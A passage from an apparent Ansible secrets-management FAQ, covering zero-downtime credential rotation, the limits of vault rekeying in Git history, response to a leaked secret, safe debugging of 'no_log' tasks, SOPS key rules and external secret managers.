<summary>15. Walk through the Two-Phase (Overlap) Credential Rotation pattern for zero-downtime password or key updates.</summary>

Say you change a database password or API key on the server, then run Ansible across 50 app nodes to update their `fleetapp.env`. Every app node fails authentication in the minutes between the DB change and its local restart. Two-phase rotation removes that downtime, in three phases.

1. Phase 1, Expand: create a second valid credential, such as `user_v2` or a secondary API key or cert, on the provider. Now `v1` and `v2` are both valid at the same time.
2. Phase 2, Roll consumers: run the Ansible rolling update with `serial`, switch all consumers to `v2`, and verify their health.
3. Phase 3, Contract: once every consumer is verified on `v2`, and connection logs show zero `v1` use, revoke or drop `v1` on the provider.
</details>

<details>
<summary>16. Why is running `ansible-vault rekey` NOT enough when an engineer who knew the production Vault password leaves the organization?</summary>

`ansible-vault rekey` re-encrypts the file in the new commit, with a new password. Every earlier commit in Git history still holds the old ciphertext, encrypted with the old password. Anyone who kept a copy of the repo, or who reads the history, and who knows the old password can still decrypt every historical secret in `vault.yml`. So when you rekey after a departure or a password compromise, you must also rotate the underlying secrets: DB passwords, tokens and keys in the target systems.
</details>

<details>
<summary>17. What is the exact 4-step incident-response sequence when a secret leaks in a Git commit or CI build log?</summary>

1. Revoke and rotate the credential immediately in the target system, such as IAM, the DB, a BMC or the registry, before anything else.
2. Audit access logs across the exposure window to determine whether the credential was used. Rotate any downstream secrets it could have read.
3. Remove the secret from current code and purge history. For Git commits, use `git filter-repo`. For a CI build log, delete the log and expire cached artifacts.
4. Add automated prevention, such as `no_log: true`, `diff: false`, or a `gitleaks` or `$ANSIBLE_VAULT` header hook, so the same leak vector cannot recur.
</details>

<details>
<summary>18. How do you debug a failing task that has `no_log: true` set without leaking secrets into shared CI logs?</summary>

Never commit `no_log: false` to Git to debug a failure in CI. Reproduce the task locally, against a staging or lab host. You can also work in an interactive SSH session, using `--limit <host>` and `ANSIBLE_ENABLE_TASK_DEBUGGER=True`. Outside CI, a temporary local override, `no_log: "{{ not debug_local | default(false) }}"`, also works. In each case, stdout is visible only on your own terminal. Fix the underlying module error, and verify that `no_log: true` is active before you commit.
</details>

<details>
<summary>19. How does `.sops.yaml` (`creation_rules`) enforce that production secrets use production KMS keys while lab secrets use developer `age` keys?</summary>

When you run `sops inventories/prod/group_vars/all/secrets.sops.yml`, SOPS matches the file path against `creation_rules` in `.sops.yaml`. The rule `path_regex: inventories/prod/.*secrets\.sops\.yml$` matches, so SOPS encrypts the file with the specified cloud KMS key, `projects/my-proj/.../cryptoKeys/sops`. Files that match `inventories/lab/.*` are encrypted with the lab `age` public keys instead. A developer therefore cannot encrypt production secrets with a dev key by mistake.
</details>

<details>
<summary>20. What is the "Bootstrap Secret" pattern combining Ansible Vault/SOPS with an external Secret Manager?</summary>

Do not store 200 separate service passwords, BMC credentials and API tokens in Git-tracked `vault.yml` files. Each password rotation would then need a Git commit and a merged pull request. Instead, store only the bootstrap configuration in Git, or use passwordless CI OIDC. Fetch every operational credential at run time from HashiCorp Vault, or from AWS or GCP Secret Manager. You keep GitOps auditability for the code, and you get central rotation, leases and access logs for the secrets.
</details>
